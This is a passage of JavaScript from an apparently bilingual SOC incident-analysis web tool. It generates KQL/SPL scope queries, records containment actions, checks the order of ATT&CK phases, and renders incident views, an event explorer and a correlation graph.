    linKql.push('| project TimeGenerated, Computer, Facility, ProcessName, SyslogMessage', '| order by TimeGenerated asc');
    bloques.push({ tipo: 'KQL', titulo: 'KQL · Linux (Syslog)', texto: linKql.join('\n') });
    bloques.push({ tipo: 'SPL', titulo: 'SPL · Linux (index=linux)', texto: ['index=linux' + splRango, '| search (' + linCl.join(' OR ') + ')', '| table _time host user process', '| sort _time'].join('\n') });
  }
  return {
    kql: bloques.filter((b) => b.tipo === 'KQL').map((b) => b.texto).join('\n\n'),
    spl: bloques.filter((b) => b.tipo === 'SPL').map((b) => b.texto).join('\n\n'),
    bloques, ventana, users, ips, hosts
  };
}
function descargarAlcance(id) {
  const inc = INCIDENTS.find((i) => i.id === id); if (!inc) return;
  const c = consultasAlcance(inc);
  if (!c) { toast(L('El incidente no tiene cuentas, IP ni equipos para buscar.', 'The incident has no accounts, IPs or hosts to search for.'), 'warn'); return; }
  const texto = [
    `# SOC Lens · ${L('Consultas de alcance', 'Scope queries')} · ${inc.id} ${inc.title}`,
    `# ${L('No se han ejecutado. Revisa los nombres de campo de tu SIEM antes de usarlas.', 'Not executed. Check the field names in your SIEM before using them.')}`,
    `# ${L('Ventana (con 30 min de margen)', 'Window (with 30 min margin)')}: ${c.ventana}`,
    `# ${L('Cuentas', 'Accounts')}: ${c.users.join(', ') || '—'}`,
    `# IP: ${c.ips.join(', ') || '—'}`,
    `# ${L('Equipos', 'Hosts')}: ${c.hosts.join(', ') || '—'}`,
    '',
    ...c.bloques.flatMap((b) => [`## ${b.titulo}`, b.texto, ''])
  ].join('\n');
  download(`alcance_${inc.id}_${stamp()}.txt`, texto);
  toast(L('Consultas de alcance descargadas', 'Scope queries downloaded'), 'ok', 1600);
}
/* Contención: acciones registradas con su hora de ejecución. Sin borrado: los errores se corrigen con una entrada nueva. */
function registrarContencion(key) {
  const acc = $('cAcc').value, obj = ($('cObj').value || '').trim(), por = ($('cPor').value || '').trim(), hora = $('cHora').value;
  if (!obj) { toast('Escribe el objetivo (equipo, cuenta o IP).', 'warn'); return; }
  const t = new Date(hora);
  if (!hora || isNaN(t)) { toast('Indica la hora de la acción.', 'warn'); return; }
  CONT[key] = [...(CONT[key] || []), { accion: acc, objetivo: obj, por, t: t.toISOString(), reg: new Date().toISOString() }];
  if (por) lsSet('analista', por);
  lsSet('cont:' + DS_KEY, CONT);
  auditLog('Contención registrada', acc + ' · ' + obj + (por ? ' · ' + por : '') + ' · ' + fmt(t));
  const inc = INCIDENTS.find((i) => i.key === key);
  if (inc) openIncident(inc.id);
  toast('Acción de contención registrada', 'ok', 1400);
}
/* Plausibilidad de la secuencia observada frente al orden de las fases de ATT&CK. Exfiltración va entre C2 e Impacto. */
const FASE_RANK = (() => { const r = { ...TAC_ORDER }; if (r['Command and Control'] != null) r['Exfiltration'] = r['Command and Control'] + 0.5; return r; })();
// Dos hallazgos solapados en el tiempo no tienen orden demostrable: no se cuentan como desvío, se informan aparte.
function plausibilidadCadena(items) {
  const hall = (items || []).map((x) => (typeof x === 'string' ? { tactic: x } : x))
    .filter((f) => f && f.tactic !== 'Other' && FASE_RANK[f.tactic] != null)
    .map((f) => { const s = Number.isFinite(+f.t0) && f.t0 != null ? +f.t0 : null; const e = Number.isFinite(+f.t1) && f.t1 != null ? +f.t1 : s; return { tactic: f.tactic, s, e }; });
  if (!hall.length) return { ok: true, texto: L('Sin fases de ATT&CK asignadas; no hay secuencia que evaluar.', 'No ATT&CK phases assigned; there is no sequence to evaluate.') };
  if (hall.length === 1) return { ok: true, texto: L('Solo se observó una fase; no hay secuencia que evaluar.', 'Only one phase was observed; there is no sequence to evaluate.') };
  if (hall.every((h) => h.s != null)) hall.sort((a, b) => a.s - b.s);
  const solapan = (a, b) => a.s != null && b.s != null && a.s <= b.e && b.s <= a.e;
  const desvios = []; let solapados = 0;
  for (let i = 0; i < hall.length; i++) for (let j = i + 1; j < hall.length; j++) {
    const a = hall[i], b = hall[j];
    if (FASE_RANK[a.tactic] <= FASE_RANK[b.tactic]) continue;
    if (solapan(a, b)) solapados++;
    else desvios.push(`${tacPlain(a.tactic)} ${L('antes de', 'before')} ${tacPlain(b.tactic)}`);
  }
  const notaSolape = solapados ? L(` ${fmtN(solapados)} par(es) de fases solapadas en el tiempo no se cuentan: su orden no es concluyente.`, ` ${fmtN(solapados)} pair(s) of phases overlapping in time are not counted: their order is not conclusive.`) : '';
  if (!desvios.length) {
    return { ok: true, texto: (solapados
      ? L('No hay desvíos claros. ', 'There are no clear deviations. ') + notaSolape.trim()
      : L('La secuencia sigue el orden habitual de la cadena de ataque.', 'The sequence follows the usual attack chain order.')) };
  }
  const ejemplos = desvios.slice(0, 3).join('; ');
  return { ok: false, texto: L(`Orden atípico (${fmtN(desvios.length)} desvío(s)): ${ejemplos}. Puede deberse a relojes desfasados, a un atacante que repite fases o a eventos sin relación. Verifica antes de concluir el alcance.`, `Unusual order (${fmtN(desvios.length)} deviation(s)): ${ejemplos}. This can come from clock skew, an attacker repeating phases, or unrelated events. Verify before concluding the scope.`) + notaSolape };
}
function fasesIncidente(inc) {
  const tacts = uniq(inc.findings.map((f) => f.tactic)).filter(Boolean);
  return tacts.sort((a, b) => (FASE_RANK[a] ?? 99) - (FASE_RANK[b] ?? 99)).map((t) => ({ t, fs: inc.findings.filter((f) => f.tactic === t) }));
}
function openIncident(id) {
  const inc = INCIDENTS.find((i) => i.id === id); if (!inc) return;
  const d = decide(inc), steps = pbSteps(inc), done = PB[inc.key] || {};
  const nKey = inc.key;
  openModal(`${inc.id} · ${inc.title}`, `
    <div class="row" data-style="align-items:flex-start"><span class="badge ${esc(inc.sev)}">${esc(inc.sev)}</span><span class="pill">Riesgo ${inc.risk}/100</span><span class="pill">${estadoInc(inc)}</span><button class="ghost sm" type="button" data-inc-scope="${esc(inc.id)}">⬇ Consultas de alcance (KQL/SPL)</button></div>
    <p class="muted" data-style="margin:8px 0">${inc.t0 ? fmt(inc.t0) : '—'} → ${inc.t1 ? fmt(inc.t1) : '—'} · ${fmtN(inc.eventCount)} eventos · ${inc.findings.length} hallazgos</p>
    <div class="dec"><b>Decisión sugerida: ${esc(d.nivel)}</b><br>${esc(d.accion)}</div>
    <h3>Playbook de respuesta</h3>
    <div class="pb">${steps.map((s) => `<label data-style="display:flex;gap:8px;align-items:flex-start;margin:7px 0;font-size:13px"><input type="checkbox" data-step="${fnv(s)}" ${done[fnv(s)] ? 'checked' : ''} data-style="width:auto;margin-top:3px"> <span>${esc(s)}</span></label>`).join('')}</div>
    <h3>Línea de tiempo ${inc.eventCount > inc.events.length ? `<span class="muted">(muestra de ${fmtN(inc.events.length)} de ${fmtN(inc.eventCount)})</span>` : ''}</h3>
    <div class="tl">${inc.events.slice(0, 200).map((e) => `<div class="ev" data-style="--c:${(FLAG[e.id] && COL[FLAG[e.id].sev]) || '#475569'}"><small class="muted">${e.aprox ? 'orden ' + (e.id + 1) : fmt(e.ts)}</small> · <b>${esc(e.user || '—')}</b> ${esc(e.ip || '')} → ${esc(e.dest || e.host || '')} · ${esc(e.detail)}</div>`).join('')}</div>
    <h3>Cadena de ataque por fase</h3>
    <p class="muted small">${esc(plausibilidadCadena(inc.findings).texto)}</p>
    ${fasesIncidente(inc).map(({ t, fs }) => `<div data-style="margin:6px 0"><b>${esc(tacPlain(t, ''))}</b> <span class="muted small">${esc(t)}</span><ul>${fs.map((f) => `<li>${esc(f.id)} · ${esc(f.title)} <span class="badge ${esc(f.sev)}">${esc(f.sev)}</span></li>`).join('')}</ul></div>`).join('') || '<p class="muted">Sin fases de ATT&amp;CK en los hallazgos.</p>'}
    ${bloqueOperacion(inc)}
    <h3>Contención registrada</h3>
    ${(CONT[inc.key] || []).length ? `<div class="table-wrap"><table><caption class="sr-only">Acciones de contención</caption><thead><tr><th scope="col">Hora de la acción</th><th scope="col">Acción</th><th scope="col">Objetivo</th><th scope="col">Responsable</th><th scope="col">Registrado</th></tr></thead><tbody>${CONT[inc.key].map((c) => `<tr><td>${fmt(new Date(c.t))}</td><td>${esc(c.accion)}</td><td>${esc(c.objetivo)}</td><td>${esc(c.por || '—')}</td><td>${fmt(new Date(c.reg))}</td></tr>`).join('')}</tbody></table></div>` : '<p class="muted">Sin acciones de contención registradas.</p>'}
    <div class="row" data-style="justify-content:flex-start;align-items:flex-end">
      <label class="field">Acción<select id="cAcc">${CONT_ACC.map((s) => `<option value="${esc(s)}">${esc(s)}</option>`).join('')}</select></label>
      <label class="field">Objetivo<input id="cObj" placeholder="Equipo, cuenta o IP"></label>
      <label class="field">Hora de la acción<input id="cHora" type="datetime-local" value="${new Date(Date.now() - new Date().getTimezoneOffset() * 60000).toISOString().slice(0, 16)}"></label>
      <label class="field">Responsable<input id="cPor" value="${esc(lsGet('analista', '') || '')}" placeholder="Nombre"></label>
      <button class="btn sm" type="button" data-cont-add="${esc(inc.key)}">Registrar acción</button>
    </div>
    <p class="muted small">Las acciones registradas no se borran; si hay un error, registra la corrección como nueva entrada.</p>
    <h3>Notas del incidente <span class="muted">(se guardan en este navegador)</span></h3>
    <textarea id="notaInc" rows="4" data-style="width:100%" placeholder="Hipótesis, validaciones, contacto…">${esc((NOTES.inc || {})[nKey] || '')}</textarea>
    <div class="row" data-style="margin-top:10px;justify-content:flex-start"><button class="ghost sm" type="button" data-open-events="${inc.id}">Ver todos los eventos</button><button class="ghost sm" type="button" data-map-inc="${inc.id}">Abrir mapa</button><button class="ghost sm" type="button" data-copy-inc="${inc.id}">⧉ Copiar resumen</button></div>`);
  $$('#mbody [data-step]').forEach((cb) => {
    cb.onchange = () => {
      if (!PB[inc.key]) PB[inc.key] = {};
      if (cb.checked) PB[inc.key][cb.dataset.step] = true; else delete PB[inc.key][cb.dataset.step];
      lsSet('pb:' + DS_KEY, PB); auditLog('Playbook', inc.id + ' · paso ' + cb.dataset.step + (cb.checked ? ' marcado' : ' desmarcado'));
      markDirty('dash', 'inc', 'rep');
      toast('Playbook actualizado', 'ok', 1400);
    };
  });
  const note = $('notaInc');
  if (note) note.oninput = () => { if (!NOTES.inc) NOTES.inc = {}; NOTES.inc[nKey] = note.value; saveNotesSoon(); auditNote('inc:' + nKey, 'Nota de incidente (' + nKey + ')'); };
}
function openIncidentEvents(inc) {
  if (!inc) return;
  const list = inc.events.slice(0, 600);
  openModal(`${inc.id} · Eventos (${fmtN(inc.eventCount)})`, `
    <p class="muted">${isUiEn() ? `Showing ${fmtN(list.length)} of ${fmtN(inc.eventCount)} events, in chronological order.` : `Se muestran ${fmtN(list.length)} de ${fmtN(inc.eventCount)} eventos, en orden cronológico.`}</p>
    <div class="table-wrap"><table><thead><tr><th>Fecha/hora</th><th>Usuario</th><th>IP</th><th>Origen</th><th>Destino</th><th>Detalle</th><th>Riesgo</th></tr></thead><tbody>
    ${list.map((e) => { const f = FLAG[e.id]; return `<tr data-id="${e.id}"><td>${e.aprox ? 'sin fecha' : fmt(e.ts)}</td><td>${esc(e.user)}</td><td>${esc(e.ip)}</td><td>${esc(e.host)}</td><td>${esc(e.dest)}</td><td>${esc(e.detail)}</td><td>${f ? `<span class="badge ${f.sev}">${f.sev}</span>` : '—'}</td></tr>`; }).join('')}
    </tbody></table></div>
    <div class="row" data-style="margin-top:10px;justify-content:flex-start"><button class="ghost sm" id="expIncCsv" type="button">⬇ Exportar evidencia CSV</button></div>`);
  const btn = $('expIncCsv');
  if (btn) btn.onclick = () => download(`evidencia_${inc.id}_${stamp()}.csv`, toCsv([
    ['Fecha/hora', 'Usuario', 'IP', 'Origen', 'Destino', 'Departamento', 'EventID', 'Acción', 'Proceso', 'Riesgo'],
    ...inc.ids.map((id) => EVT[id]).filter(Boolean).map((e) => [e.aprox ? '' : fmt(e.ts), e.user, e.ip, e.host, e.dest, e.dept, e.eid, e.action, e.proc, (FLAG[e.id] || {}).sev || ''])
  ]));
}
function copyFindingSummary(key) {
  const f = FINDINGS.find((x) => x.key === key); if (!f) return;
  copyText(`[${f.sev}] ${f.title}\n${f.desc}\nPor qué: ${f.justification}\nRemediación: ${f.accion}\nMITRE: ${f.mitre.join(', ') || '—'}\nEvidencias: ${f.evidenceTotal}`);
}
function copyIncidentSummary(id) {
  const inc = INCIDENTS.find((i) => i.id === id); if (!inc) return;
  const d = decide(inc), rem = remediacion(inc);
  copyText(`${inc.id} · ${inc.title} [${inc.sev}] · Riesgo ${inc.risk}/100 · ${estadoInc(inc)}\n${inc.t0 ? fmt(inc.t0) : '—'} → ${inc.t1 ? fmt(inc.t1) : '—'}\n\n${narrativa(inc)}\n\nDecisión: ${d.nivel}. ${d.accion}\n\nContener:\n- ${rem.contener.join('\n- ')}\n\nInvestigar:\n- ${rem.investigar.join('\n- ')}\n\nPrevenir:\n- ${rem.prevenir.join('\n- ')}`);
}


/* ---------- PNG de SVG ---------- */
async function svgToPng(svg, scale = 2) {
  try {
    if (!svg) return null;
    const vb = svg.viewBox && svg.viewBox.baseVal;
    const w = (vb && vb.width) || 900, h = (vb && vb.height) || 470;
    const clone = svg.cloneNode(true);
    clone.setAttribute('xmlns', 'http://www.w3.org/2000/svg');
    clone.setAttribute('width', w);
    clone.setAttribute('height', h);
    clone.setAttribute('font-family', 'system-ui,Segoe UI,Roboto,sans-serif');
    const data = new XMLSerializer().serializeToString(clone);
    const img = new Image();
    const url = await new Promise((resolve) => {
      img.onload = () => {
        try {
          const c = document.createElement('canvas');
          c.width = Math.round(w * scale); c.height = Math.round(h * scale);
          const ctx = c.getContext('2d');
          ctx.fillStyle = '#060b15'; ctx.fillRect(0, 0, c.width, c.height);
          ctx.drawImage(img, 0, 0, c.width, c.height);
          resolve(c.toDataURL('image/png'));
        } catch (_) { resolve(null); }
      };
      img.onerror = () => resolve(null);
      img.src = 'data:image/svg+xml;charset=utf-8,' + encodeURIComponent(data);
    });
    return url;
  } catch (_) { return null; }
}
async function downloadSvgPng(svg, name) {
  const url = await svgToPng(svg, 2);
  if (!url) { toast('No se pudo generar la imagen en este navegador.', 'err'); return; }
  const a = document.createElement('a');
  a.href = url; a.download = name; document.body.appendChild(a); a.click(); a.remove();
  toast('Imagen descargada', 'ok');
}

/* ---------- render: correlación ---------- */

async function graphPng() {
  const svg = $('graph').querySelector('svg');
  if (!svg) { toast('Primero genera el grafo.', 'warn'); return; }
  await downloadSvgPng(svg, `correlacion_${stamp()}.png`);
}

/* ---------- render: explorador ---------- */
const QFIELDS = new Set(['user', 'ip', 'host', 'dest', 'dept', 'eid', 'sev', 'cat', 'sheet', 'flag']);
/* Alias en inglés de los campos y de los valores de severidad (la búsqueda acepta ambos idiomas). */
const QALIAS = { severity: 'sev', category: 'cat', eventid: 'eid', account: 'user', source: 'ip', destination: 'dest', department: 'dept' };
const SEV_ALIAS = { critical: 'crítico', critico: 'crítico', high: 'alto', medium: 'medio', low: 'bajo' };
function parseQuery(q) {
  const f = { text: [], neg: [], fields: {} };
  const tokens = String(q || '').match(/"[^"]*"|\S+/g) || [];
  tokens.forEach((raw) => {
    let t = raw, neg = false;
    if (t.startsWith('-') && t.length > 1) { neg = true; t = t.slice(1); }
    t = t.replace(/^"|"$/g, '');
    const m = t.match(/^([a-z]+):(.+)$/i);
    const campo = m ? (QALIAS[m[1].toLowerCase()] || m[1].toLowerCase()) : '';
    if (m && QFIELDS.has(campo)) {
      const valor = m[2].replace(/^"|"$/g, '').toLowerCase();
      const item = { k: campo, v: campo === 'sev' ? (SEV_ALIAS[norm(valor)] || valor) : valor };
      if (neg) f.neg.push(item); else f.fields[item.k] = item.v;
      return;
    }
    (neg ? f.neg : f.text).push(t.toLowerCase());
  });
  return f;
}
function evText(e) {
  return low([e.user, e.ip, e.host, e.dest, e.dept, e.sheet, e.action, e.proc, e.eid, e.detail].join(' '));
}
function evMatch(e, f) {
  const check = (k, v) => {
    if (k === 'sev') return !!FLAG[e.id] && norm(FLAG[e.id].sev) === norm(v);
    if (k === 'cat') return !!FLAG[e.id] && [...FLAG[e.id].cats].some((c) => norm(c).includes(norm(v)) || norm(CAT_EN[c] || '').includes(norm(v)));
    if (k === 'flag') return v === 'si' ? !!FLAG[e.id] : v === 'no' ? !FLAG[e.id] : true;
    if (k === 'eid') return low(e.eid).includes(v);
    return low(e[k]).includes(v);
  };
  for (const [k, v] of Object.entries(f.fields)) { if (!check(k, v)) return false; }
  for (const x of f.neg) { if (check(x.k, x.v)) return false; }
  const hay = evText(e);
  return f.text.every((t) => hay.includes(t)) && f.neg.filter((x) => !x.k).every((x) => !hay.includes(x.v));
}
const SORTV = { ts: (e) => e.aprox ? 0 : +e.ts, user: (e) => e.user, ip: (e) => e.ip, host: (e) => e.host, dest: (e) => e.dest, dept: (e) => e.dept, eid: (e) => e.eid, detail: (e) => e.detail, sev: (e) => SEV[(FLAG[e.id] || {}).sev] || 0 };
function filtrarExplorador() {
  const f = parseQuery($('q').value);
  const relH = $('dRel') && TIMED.length ? (parseInt($('dRel').value, 10) || 0) : 0;
  const refT = TIMED.length ? +TIMED[TIMED.length - 1].ts : 0;
  const d1 = relH ? new Date(refT - relH * 3600000) : ($('dFrom').value ? new Date($('dFrom').value + 'T00:00:00') : null);
  const d2 = relH ? null : ($('dTo').value ? new Date($('dTo').value + 'T23:59:59') : null);
  const sv = $('sevSel').value;
  const only = $('flagOnly').checked;
  const list = EVT.filter((e) => evMatch(e, f)
    && (!d1 || (!e.aprox && e.ts >= d1))
    && (!d2 || (!e.aprox && e.ts <= d2))
    && (!sv || (FLAG[e.id] && FLAG[e.id].sev === sv))
    && (!only || FLAG[e.id]));
  const key = SORTV[expState.sortKey] || SORTV.ts;
  list.sort((a, b) => { const x = key(a), y = key(b); return (x > y ? 1 : x < y ? -1 : 0) * expState.dir; });
  return list;
}
function renderExplorer() {
  if (!analyzed) return;
  EXPL = filtrarExplorador();
  const PAGE = expState.pageSize;
  const pages = Math.max(1, Math.ceil(EXPL.length / PAGE));
  expState.page = clamp(expState.page, 0, pages - 1);
  const slice = EXPL.slice(expState.page * PAGE, (expState.page + 1) * PAGE);
  const flagged = EXPL.filter((e) => FLAG[e.id]).length;
  $('qCount').textContent = isUiEn() ? `${fmtN(EXPL.length)} of ${fmtN(EVT.length)} events · ${fmtN(flagged)} with finding` : `${fmtN(EXPL.length)} de ${fmtN(EVT.length)} eventos · ${fmtN(flagged)} con hallazgo`;
  $('pg').textContent = isUiEn() ? `Page ${expState.page + 1} of ${pages}` : `Página ${expState.page + 1} de ${pages}`;
  $('expBody').innerHTML = slice.map((e) => {
    const sv = (FLAG[e.id] || {}).sev;
    return `<tr data-id="${e.id}" tabindex="0" data-style="background:${sv ? TINT[sv] : 'transparent'}">
      <td>${e.aprox ? '<span class="muted">sin fecha</span>' : fmt(e.ts)}</td><td>${esc(e.user)}</td><td>${esc(e.ip)}</td><td>${esc(e.host)}</td><td>${esc(e.dest)}</td><td>${esc(e.dept)}</td>
      <td>${esc(e.eid)}</td><td>${esc(e.detail)}</td><td>${sv ? `<span class="badge ${esc(sv)}">${esc(sv)}</span>` : '<span class="muted">—</span>'}</td></tr>`;
  }).join('') || '<tr><td colspan="9">Sin resultados con estos filtros.</td></tr>';
  $('prev').disabled = expState.page <= 0;
  $('first').disabled = expState.page <= 0;
  $('next').disabled = expState.page >= pages - 1;
  $('last').disabled = expState.page >= pages - 1;
  $$('th.sort').forEach((th) => {
    const on = th.dataset.s === expState.sortKey;
    th.setAttribute('aria-sort', on ? (expState.dir > 0 ? 'ascending' : 'descending') : 'none');
  });
}
let explTimer = null;
function renderExplorerSoon() {
  clearTimeout(explTimer);
  explTimer = setTimeout(renderExplorer, 160);
}
function openEvent(id) {
  const e = EVT[id]; if (!e) return;
  const fl = FLAG[id];
  const related = e.aprox ? [] : EVT.filter((x) => x.id !== id && !x.aprox && ((e.user && x.user === e.user) || (e.ip && x.ip === e.ip) || (e.host && x.host === e.host) || (e.dest && x.dest === e.dest)) && Math.abs(x.ts - e.ts) <= 30 * 60000).slice(0, 18);
  const incs = INCIDENTS.filter((i) => i.events.some((x) => x.id === id));
  const nKey = String(id);
  const campos = [
    ['Fecha/hora', e.aprox ? 'sin fecha válida' : fmt(e.ts)], ['Usuario', e.user], ['IP origen', e.ip], ['Equipo de origen', e.host], ['Equipo de destino', e.dest],
    ['Departamento', e.dept], ['Hoja', e.sheet], ['Event ID', e.eid], ['Acción', e.action], ['Proceso / Comando', e.proc],
    ['Tipo de logon', e.logon], ['Resultado', e.isFail ? 'Fallido' : e.isOk ? 'Exitoso' : '—'], ['Excluido', e.ignored ? 'Sí (allowlist)' : 'No']
  ];
  openModal(`Evento ${id + 1}`, `
    <div class="row" data-style="justify-content:flex-start">${fl ? `<span class="badge ${esc(fl.sev)}">${esc(fl.sev)}</span>` : ''}${fl ? `<span class="muted small">${esc([...fl.cats].join(', '))}</span>` : ''}</div>
    <div class="table-wrap" data-style="margin-top:10px"><table>${campos.map(([k, v]) => `<tr><th scope="row" data-style="width:190px">${esc(k)}</th><td>${esc(v || '—')}</td></tr>`).join('')}</table></div>
    <h3>Consultar IP en servicios externos</h3>
    <p class="muted">Estos enlaces envían el valor a servicios de terceros y no se abren automáticamente.</p>
    <div>${enlaces('IP', e.ip)}</div>
    ${fl && fl.findings.length ? `<h3>Hallazgos relacionados</h3><div class="sugg">${fl.findings.map((fid) => { const f = FINDINGS.find((x) => x.id === fid); return f ? `<button class="ghost sm" type="button" data-fkey="${esc(f.key)}">${f.id} · ${esc(f.title)}</button>` : ''; }).join('')}</div>` : ''}
    <h3>Eventos relacionados (±30 min, mismo usuario, IP o equipo)</h3>
    ${related.length ? evTable(related, 12) : '<p class="muted">Sin eventos relacionados.</p>'}
    ${incs.length ? `<h3>Incidente y detalles</h3><div class="sugg">${incs.map((i) => `<button class="ghost sm" type="button" data-open-inc="${i.id}">${i.id} · ${esc(i.title)}</button><button class="ghost sm" type="button" data-map-inc="${i.id}">Ver mapa</button>`).join('')}</div>` : ''}
    <h3>Notas del analista <span class="muted">(se guardan en este navegador)</span></h3>
    <textarea id="notaEv" rows="4" data-style="width:100%" placeholder="Observaciones, validación con el usuario…">${esc((NOTES.ev || {})[nKey] || '')}</textarea>
    <div class="row" data-style="margin-top:10px;justify-content:flex-start"><button class="ghost sm" type="button" data-copy-event="${id}">⧉ Copiar evento</button><button class="ghost sm" type="button" data-open-entity="Usuario" data-entity-val="${esc(e.user)}">Ver usuario</button></div>`);
  const note = $('notaEv');
  if (note) note.oninput = () => { if (!NOTES.ev) NOTES.ev = {}; NOTES.ev[nKey] = note.value; saveNotesSoon(); auditNote('ev:' + nKey, 'Nota de evento (' + nKey + ')'); };
}
function setExplorerQuery(q) {
  $('q').value = q;
  expState.page = 0;
  showTab('explo');
  renderExplorer();
}

function renderEntities() {
  if (!analyzed) return;
  const rows = Object.entries(RISK).filter(([k]) => !entType || k.startsWith(entType + ':')).sort((a, b) => b[1].score - a[1].score);
  const max = Math.max(1, ...rows.map((r) => r[1].score));
  $('entBody').innerHTML = rows.map(([k, v]) => {
    const i = k.indexOf(':'); const t = k.slice(0, i), val = k.slice(i + 1);
    return `<tr><td>${esc(t)}</td><td><b>${esc(val)}</b></td><td>${fmtN(v.score)}</td><td>${fmtN(v.n)}</td><td>${fmtN(v.events)}</td><td><div class="bar-track"><div class="bar" data-style="width:${(v.score / max * 100).toFixed(0)}%"></div></div></td>
      <td><button class="ghost sm" type="button" data-open-entity="${esc(t)}" data-entity-val="${esc(val)}">Ver</button></td></tr>`;
  }).join('') || '<tr><td colspan="7">Sin entidades con riesgo.</td></tr>';
}


/* =========================================================
   Correlación: constelación en estrella y ficha de entidad
   ========================================================= */
let gAttackMode = false, ATTACK_STEPS = [], gPos = {}, gDrag = null, gDragged = false;
function graphNodeKind(n) {
  if (n.type === 'user') return 'user';
  if (n.type === 'ip') return n.ext ? 'globe' : 'building';
  return n.kind || hostKind(n.label);
}
function graphNodeColor(n) {
  if (n.type === 'ip') return n.ext ? '#f43f5e' : '#f97316';
  if (n.type === 'user') return '#8b5cf6';
  return n.kind === 'server' ? '#22d3ee' : '#38bdf8';
}
function renderGraph() {
  if (!analyzed) return;
  const sel = $('gInc').value;
  const inc = sel ? INCIDENTS.find((i) => i.id === sel) : null;
  const base = inc ? inc.events : EVT.filter((e) => !e.ignored);
  const TOP = 7;
  const counts = (getter) => {
    const m = new Map();
    base.forEach((e) => { const v = getter(e); if (v) m.set(v, (m.get(v) || 0) + 1); });
    return [...m.entries()].sort((a, b) => b[1] - a[1]).slice(0, TOP);
  };
  const ips = counts((e) => e.ip).map(([label, n]) => ({ key: 'I' + label, label, type: 'ip', n, ext: !isPrivate(label) }));
  const users = counts((e) => e.user).map(([label, n]) => ({ key: 'U' + label, label, type: 'user', n }));
  const hosts = counts(hostOf).map(([label, n]) => ({ key: 'H' + label, label, type: 'host', n, kind: hostKind(label) }));
  if (!ips.length && !users.length && !hosts.length) {
    $('graph').innerHTML = '<div class="empty" data-style="margin:8px"><b>Sin datos para dibujar</b>El incidente no tiene usuarios, IP o destinos identificados.</div>';
    return;
  }
  ATTACK_STEPS = attackStepsFor(inc || null);
  const firstByNode = new Map();
  ATTACK_STEPS.forEach((st) => (st.nodes || []).forEach((k) => { if (!firstByNode.has(k)) firstByNode.set(k, st.n); }));
  const W = 1240, H = 1000, cx = 620, cy = 480;
  const centerType = $('gCenter') ? $('gCenter').value : 'user';
  let center = centerType === 'host' ? hosts[0] : centerType === 'ip' ? ips[0] : users[0];
  if (!center) center = users[0] || hosts[0] || ips[0];
  const others = {
    ips: ips.filter((n) => n !== center),
    users: users.filter((n) => n !== center),
    hosts: hosts.filter((n) => n !== center)
  };
  const place = (list, radius, offset) => list.forEach((n, i) => {
    const a = -Math.PI / 2 + (i * Math.PI * 2) / Math.max(1, list.length) + offset;
    n.x = cx + Math.cos(a) * radius;
    n.y = cy + Math.sin(a) * radius;
    n.key = (n.type === 'ip' ? 'I' : n.type === 'user' ? 'U' : 'H') + n.label;
  });
  place(others.ips, 180, 0.18);
  place(others.users, 320, -0.1);
  place(others.hosts, 420, 0.22);
  if (center) { center.x = cx; center.y = cy; }
  const nodes = [center, ...others.ips, ...others.users, ...others.hosts].filter(Boolean);
  nodes.forEach((n) => { if (n !== center && gPos[n.key]) { n.x = gPos[n.key].x; n.y = gPos[n.key].y; } });
  const nodeMap = Object.fromEntries(nodes.map((n) => [n.key, n]));
  const edgeMap = new Map();
  const addEdge = (a, b, e) => {
    if (!nodeMap[a] || !nodeMap[b]) return;
    const k = a + '>' + b;
    if (!edgeMap.has(k)) edgeMap.set(k, { a, b, n: 0, sev: null });
    const x = edgeMap.get(k); x.n++;
    const sv = FLAG[e.id] && FLAG[e.id].sev;
    if (sv && (!x.sev || SEV[sv] > SEV[x.sev])) x.sev = sv;
  };
  base.forEach((e) => {
    const h = hostOf(e);
    if (e.ip && e.user) addEdge('I' + e.ip, 'U' + e.user, e);
    if (e.user && h) addEdge('U' + e.user, 'H' + h, e);
    if (e.ip && h) addEdge('I' + e.ip, 'H' + h, e);
  });
  let s = `<svg id="corrSvg" viewBox="0 0 ${W} ${H}" width="100%" role="img" aria-label="Mapa de correlación en estrella" font-family="system-ui,Segoe UI,sans-serif" data-style="display:block;min-width:1100px">
  <defs>
    <radialGradient id="starBg" cx="50%" cy="46%" r="55%"><stop offset="0" stop-color="#0b1830"/><stop offset="1" stop-color="#060b15"/></radialGradient>
    <pattern id="starGrid" width="32" height="32" patternUnits="userSpaceOnUse"><path d="M32 0H0V32" fill="none" stroke="#16233a" stroke-width="1"/></pattern>
    <filter id="starGlow"><feGaussianBlur stdDeviation="4" result="b"/><feMerge><feMergeNode in="b"/><feMergeNode in="SourceGraphic"/></feMerge></filter>
    <marker id="starArrow" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="6" markerHeight="6" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#f97316"/></marker>
  </defs>
  <rect x="0" y="0" width="${W}" height="${H}" fill="url(#starBg)"/>
  <rect x="0" y="0" width="${W}" height="${H}" fill="url(#starGrid)" opacity=".35"/>
  <circle cx="${cx}" cy="${cy}" r="180" fill="none" stroke="#22304d" stroke-dasharray="3 7" opacity=".7"/>
  <circle cx="${cx}" cy="${cy}" r="320" fill="none" stroke="#22304d" stroke-dasharray="3 7" opacity=".55"/>
  <circle cx="${cx}" cy="${cy}" r="420" fill="none" stroke="#22304d" stroke-dasharray="3 7" opacity=".4"/>
  <text x="${cx}" y="34" text-anchor="middle" fill="#94a3b8" font-size="11" font-weight="800" letter-spacing="1.4">MAPA DE CORRELACIÓN · CENTRO: ${esc(center ? center.label : '—')}${inc ? ` · ${esc(inc.id)}` : ''}</text>`;

  /* spokes centro → entidades */
  nodes.forEach((n) => {
    if (n === center) return;
    const c = n.ext ? '#f43f5e' : n.type === 'user' ? '#8b5cf6' : n.type === 'host' ? '#22d3ee' : '#f97316';
    s += `<line x1="${cx}" y1="${cy}" x2="${n.x}" y2="${n.y}" stroke="${c}" stroke-opacity="${gAttackMode ? .05 : .11}" stroke-width="1.1"/>`;
  });
  /* conexiones reales: solo las más fuertes para que la estrella se lea */
  [...edgeMap.values()].sort((a, b) => b.n - a.n).slice(0, gAttackMode ? 18 : 6).forEach((x) => {
    const A = nodeMap[x.a], B = nodeMap[x.b];
    const col = x.sev ? COL[x.sev] : '#64748b';
    const mx = (A.x + B.x) / 2 + (A.x < B.x ? 0 : 0);
    const my = (A.y + B.y) / 2;
    s += `<path d="M${A.x},${A.y} Q${mx},${my} ${B.x},${B.y}" fill="none" stroke="${col}" stroke-width="${Math.min(4, 1 + x.n / 6)}" stroke-opacity="${gAttackMode ? .08 : (x.sev ? .75 : .28)}"><title>${esc(A.label)} ↔ ${esc(B.label)} · ${x.n} evento(s)</title></path>`;
  });
  /* nodos */
  const drawNode = (n) => {
